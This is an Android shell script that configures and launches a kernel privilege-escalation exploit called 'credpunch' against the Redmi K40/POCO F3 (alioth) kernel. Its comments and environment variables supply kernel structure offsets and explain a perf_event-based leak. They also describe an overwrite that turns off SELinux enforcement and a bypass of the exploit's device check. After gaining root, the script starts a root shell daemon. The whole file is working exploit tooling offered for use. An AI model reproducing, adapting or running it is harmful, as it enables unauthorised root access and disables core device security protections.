#!/system/bin/sh
# Redmi K40 / POCO F3 / Mi 11X (alioth)  ·  KernelSU / RMOP credpunch  K40 profile
# 内核: 4.19.157-perf-g92c089fc2d37  (HyperOS OS1.0.10.0.TKHCNXM, Android 13)
#
# 与 Find X3 原版 run-pedm00.sh 的差异（全部来自对 K40 boot.img 内核实测反汇编）:
#   GL_FORCE=1      绕过 credpunch 的 PEDM00 设备门禁
#   GL_SELINUX / GL_SCRATCH / GL_INITCRED / GL_INITTASK 改为 K40 偏移
#   GL_CROFF/GL_REALCRED  = 0x7e8/0x7e0 (K40 task_struct)
#   GL_STC_OFF/REG/WINLEN/SLOTSTEP 改为 K40 __set_task_comm / task_struct 布局
#   GL_SIGFILE=k40.sig   perf_text_base 的 K40 函数区间签名
#   credpunch 二进制已把收尾清理的 0x8e8 patch 为 K40 的 pi_blocked_on=0x8d8
#     （因此这里不设 GL_NOPICLEAR，收尾会正确清 task->pi_blocked_on）
#   GL_PERM=1 + GL_SELINUX=0x3b05000: kind3 在 selinux_state+1 写入低字节为 0
#     的指针 => 运行期 enforcing 字节变 0（与 Find X3 原版同一已实测机制）
#   GL_ZEROSIG 不需要（0x32866f0 只是启动参数存储 selinux_enforcing_boot，不是 live 开关）
#   GL_RCRED=1 GL_RETRY=2 保持原版自愈重试
#   GL_KO 不用：Find X3 的 rootspawn.ko/ksu32715.ko 与 K40 模块 CRC/vermagic 不匹配；
#     改用 GL_EXEC 在提权后的 fork 里以 root 直接拉起 rootshelld 守护进程。
#   K40 的 perf 泄漏可用性已从固件离线核实：
#     K40 内核有 perf_event LSM hooks（security_perf_event_open/write）；
#     Android init 的 TestPerfEventSelinux 会得 EACCES 并设 sys.init.perf_lsm_hooks=1；
#     init.rc 随即将 /proc/sys/kernel/perf_event_paranoid 设为 -1；
#     固件 plat_sepolicy.cil 允许 shell self:perf_event { open kernel read write }；
#     perf_text_base/perf_find_task 都走 pid=0 的 per-thread 事件，被策略允许。
#
# 注意：仅把本脚本和配套文件放到 /data/local/tmp 后，由 shell (Shizuku/adb) 执行。
# 成功判据：/sys/fs/selinux/enforce == 0 且 rootshell -c id 显示 uid=0。
# 本脚本末尾 exec ./credpunch（与 Find X3 原版一致，perf 采样在当前线程进行）。

for v in $(env | cut -d= -f1); do
    case "$v" in
        GL_*) unset "$v" 2>/dev/null ;;
    esac
done

export GL_ATTR=cred GL_AUTO=1 GL_PERM=1 GL_RCRED=1 GL_RETRY=2
export GL_FORCE=1
export GL_CROFF=0x7e8 GL_REALCRED=0x7e0
export GL_INITCRED=0x2dabc28 GL_INITTASK=0x2d9bfc0
export GL_SELINUX=0x3b05000 GL_SCRATCH=0x3b05800
export GL_STC_OFF=0x24b400 GL_STC_REG=20 GL_WINLEN=0x100
export GL_SLOTSTEP=0x1140
export GL_COMM=0x7f0 GL_PIBO=0x8d8
export GL_SIGFILE=/data/local/tmp/k40.sig
export GL_PLOG=/data/local/tmp/credpunch-log-alioth.txt
# 提权后的 fork 进程执行: 写 ready 标记, 清掉旧 socket, 拉起 rootshelld (自行 daemonize)
export GL_EXEC='echo READY > /data/local/tmp/root-ready-alioth.txt; /system/bin/rm -f /data/local/tmp/rksh.sock; /data/local/tmp/rootshelld >/data/local/tmp/rootshelld.log 2>&1 &'

cd /data/local/tmp || exit 1
exec ./credpunch
